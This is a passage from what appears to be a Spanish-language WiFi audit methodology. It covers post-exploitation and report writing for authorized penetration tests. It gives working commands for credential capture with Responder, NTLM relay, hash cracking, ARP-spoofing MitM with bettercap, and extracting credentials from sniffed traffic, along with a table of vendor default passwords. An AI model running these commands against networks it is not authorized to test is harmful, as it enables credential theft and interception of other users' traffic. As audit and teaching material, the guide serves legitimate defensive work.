# Fase 5 — Post-Explotacion y Reporte

---

## 7.1 Reconocimiento Post-Acceso

```bash
# Obtener IP
dhclient wlan0 && ip addr show wlan0

# Reconocimiento basico
nmap -sn 192.168.1.0/24                             # hosts activos
nmap -sV -sC [RANGO]/24                             # servicios
nmap --script http-default-accounts [RANGO]/24      # creds por defecto
nmap --script snmp-info [GATEWAY]                   # info SNMP del AP

# Panel admin del AP
curl -v http://[GATEWAY]   # probar admin/admin, admin/password, admin/[vacio]

# Compartidos SMB
nmap --script smb-enum-shares [RANGO]/24
```

---

## 7.2 Post-Explotacion Avanzada

### Panel de Gestion de APs y Controllers

Tras obtener acceso a la red WiFi, intentar acceder al panel de gestion:

```bash
# Identificar gateway / controlador
ip route show | grep default

# Escanear puertos de gestion comunes
nmap -sV -p 80,443,22,23,161,8080,8443,4343,8211,8291,8728 [GATEWAY]
# 4343 = Aruba controller web
# 8211 = Aruba PAPI protocol (UDP — vector critico)
# 8291/8728 = MikroTik

# SNMP (credenciales en texto claro si v1/v2c)
snmpwalk -v2c -c public [GATEWAY] 1.3.6.1.2.1.1
onesixtyone -c /usr/share/seclists/Discovery/SNMP/common-snmp-community-strings.txt [GATEWAY]
```

### CVEs Criticas de Controllers WiFi

| CVE | Fabricante | Severidad | Descripcion |
|-----|-----------|-----------|-------------|
| CVE-2025-20188 | Cisco WLC | CRITICO | JWT hardcodeado → RCE como root sin autenticacion |
| CVE-2022-20695 | Cisco WLC | 10.0 | Bypass de autenticacion → login remoto |
| CVE-2024-42509 | Aruba | CRITICO | Command injection via PAPI (UDP 8211) sin autenticacion |
| CVE-2024-47460 | Aruba | CRITICO | Command injection en AOS-8/AOS-10 |
| CVE-2025-27212 | UniFi | 9.8 | Command injection desde red de gestion |

### Credenciales por Defecto de APs/Controllers

| Fabricante | Modelo/Tipo | Usuario | Password | IP/Puerto |
|-----------|-------------|---------|----------|-----------|
| **Cisco** | AP standalone | Cisco | Cisco | - |
| **Cisco** | WLC (configurado en wizard) | admin | admin | :443 |
| **Aruba** | Controller (ArubaOS) | admin | admin | :4343 |
| **Aruba** | Recovery mode | password | forgetme! | consola |
| **Ubiquiti** | UniFi AP (SSH, no adoptado) | ubnt | ubnt | :22 |
| **Ruckus** | Controller / APs | super | sp-admin | :443 |
| **Ruckus** | Alternativo | admin | admin | :443 |
| **MikroTik** | RouterOS | admin | (vacio) | :8291 |
| **TP-Link** | Consumer | admin | admin | 192.168.0.1 |
| **Netgear** | Consumer | admin | password | 192.168.1.1 |

### LLMNR/NBT-NS Poisoning (Responder)

Si la red interna tiene hosts Windows, Responder captura credenciales de dominio explotando protocolos de resolucion de nombres legacy (LLMNR UDP/5355, NBT-NS UDP/137):

```bash
# Capturar credenciales NetNTLMv2 via poisoning
sudo responder -I wlan0 -dwPv

# Los hashes aparecen en /opt/Responder/logs/
# Crackear con hashcat:
hashcat -m 5600 hashes.txt rockyou.txt -r best64.rule   # NTLMv2
hashcat -m 5500 hashes.txt rockyou.txt                   # NTLMv1/MSCHAPv2

# Relay attack (sin necesidad de crackear):
impacket-ntlmrelayx -tf targets.txt -smb2support
# Redirige la autenticacion capturada a otro host
```

### VLAN Hopping

```bash
# Si el AP asigna una VLAN de invitados (ej. VLAN 10):
# Verificar si hay VLAN trunking
nmap --script broadcast-dhcp-discover
# Si multiples DHCP servers responden = posible trunk

# Con acceso al panel del AP, verificar configuracion de VLANs
# Intentar cambiar VLAN assignment si se tienen creds admin
```

### ARP Spoofing / MitM

```bash
# MitM con bettercap (ya en la red)
sudo bettercap -iface wlan0

# En consola bettercap:
net.probe on
net.recon on
set arp.spoof.targets [IP_VICTIMA]
arp.spoof on
net.sniff on
set net.sniff.output /tmp/mitm_cap.pcap

# Extraer credenciales HTTP/FTP del trafico
net.sniff.local true
```

---

## 7.3 Demostracion de Impacto

El informe debe mostrar **que se podia hacer**, no solo **que se entro**.

```bash
# Capturar trafico de otros usuarios (red abierta)
tcpdump -i wlan0 -w /tmp/trafico_red.pcap

# Extraer credenciales HTTP del trafico
tshark -r /tmp/trafico_red.pcap \
  -Y "http.request.method == POST" \
  -T fields -e http.host -e urlencoded-form.value | head -20

# Screenshot del panel admin del router = evidencia clara de impacto
# NO cambiar ninguna configuracion
```

---

## 7.4 Estructura del Informe Final

### Portada
```
INFORME DE AUDITORIA WIFI — [CLIENTE]
Clasificacion: CONFIDENCIAL
Version: 1.0 | Fecha: [FECHA]
Auditor: [NOMBRE/EMPRESA]
Periodo: [INICIO] — [FIN]
Metodologia: OWISAM + SANS Enterprise Wireless
```

### Resumen Ejecutivo (sin tecnicismos)

Responder:
- ¿Estado general de seguridad? (Critico / Alto / Medio / Bajo)
- ¿Que puede hacer un atacante HOY?
- ¿Cuales son las 3 acciones mas urgentes?

```markdown
Durante la auditoria del [FECHA] al [FECHA] se evaluaron N puntos de acceso.
Se identificaron N vulnerabilidades criticas que permiten a un atacante obtener
acceso completo a la red corporativa desde el exterior en menos de X minutos.

Prioridades inmediatas:
1. Deshabilitar WPS en todos los APs (1 hora)
2. Actualizar firmware (1 semana)
3. Implementar contraseñas WiFi fuertes (1 dia)
```

### Hallazgo — Template

```markdown
## VULN-001: WPS PIN Activo — Acceso en 7 segundos

OWISAM: TR-006 | Severidad: CRITICO
CVSS 3.1: 8.8 (AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N)
AP: "EmpresaCorp" (AA:BB:CC:DD:EE:FF)

### Descripcion
El AP tiene WPS activo con chipset Ralink RT5370 vulnerable a Pixie Dust.
El ataque explota generacion debil de nonces, recuperando el PIN en segundos.

### Evidencia
- Herramienta: reaver 1.6.5 con modulo Pixie Dust (-K 1)
- Duracion: 7 segundos
- [Screenshot del output de reaver]

### Impacto
- Acceso completo a red corporativa sin credenciales
- Explotable desde estacionamiento (señal -65 dBm exterior)
- Movimiento lateral demostrado (N hosts accesibles)

### Remediacion
Inmediata: Wireless Settings → WPS → Disabled
Verificacion: wash -i wlan0mon (no debe mostrar el AP)
Plazo: 24 horas
```

### Plan de Remediacion

```markdown
| Prioridad | Accion | Esfuerzo | Plazo |
|-----------|--------|---------|-------|
| INMEDIATO | Deshabilitar WPS todos los APs | 30 min | 24h |
| INMEDIATO | Cambiar PSK WiFi (>20 chars) | 15 min | 24h |
| CORTO | Actualizar firmware todos los APs | 4h | 30 dias |
| CORTO | Implementar WPA3 (sin Transition Mode) | 2h | 30 dias |
| CORTO | Habilitar MFP/PMF (802.11w) Required | 1h | 30 dias |
| MEDIO | WIDS/WIPS (Kismet, Aruba RFProtect, etc.) | 2 semanas | 90 dias |
| MEDIO | Segmentacion VLANs (Corp/Guest/IoT/Mgmt) | 1 semana | 90 dias |
| MEDIO | Cambiar credenciales admin por defecto | 1h | 30 dias |
| LARGO | Migrar Enterprise de PEAP a EAP-TLS | 1 mes | 180 dias |
```

---

## 7.5 Checklist de Cierre

```
[ ] Interfaz restaurada: airmon-ng stop wlan0mon
[ ] NetworkManager reiniciado: systemctl start NetworkManager
[ ] Capturas y evidencias cifradas (gpg)
[ ] PSKs y credenciales eliminadas del entorno de trabajo
[ ] Hallazgos criticos comunicados verbalmente al cliente
[ ] Informe entregado en plazo acordado
[ ] Seguimiento programado para verificar remediaciones
```
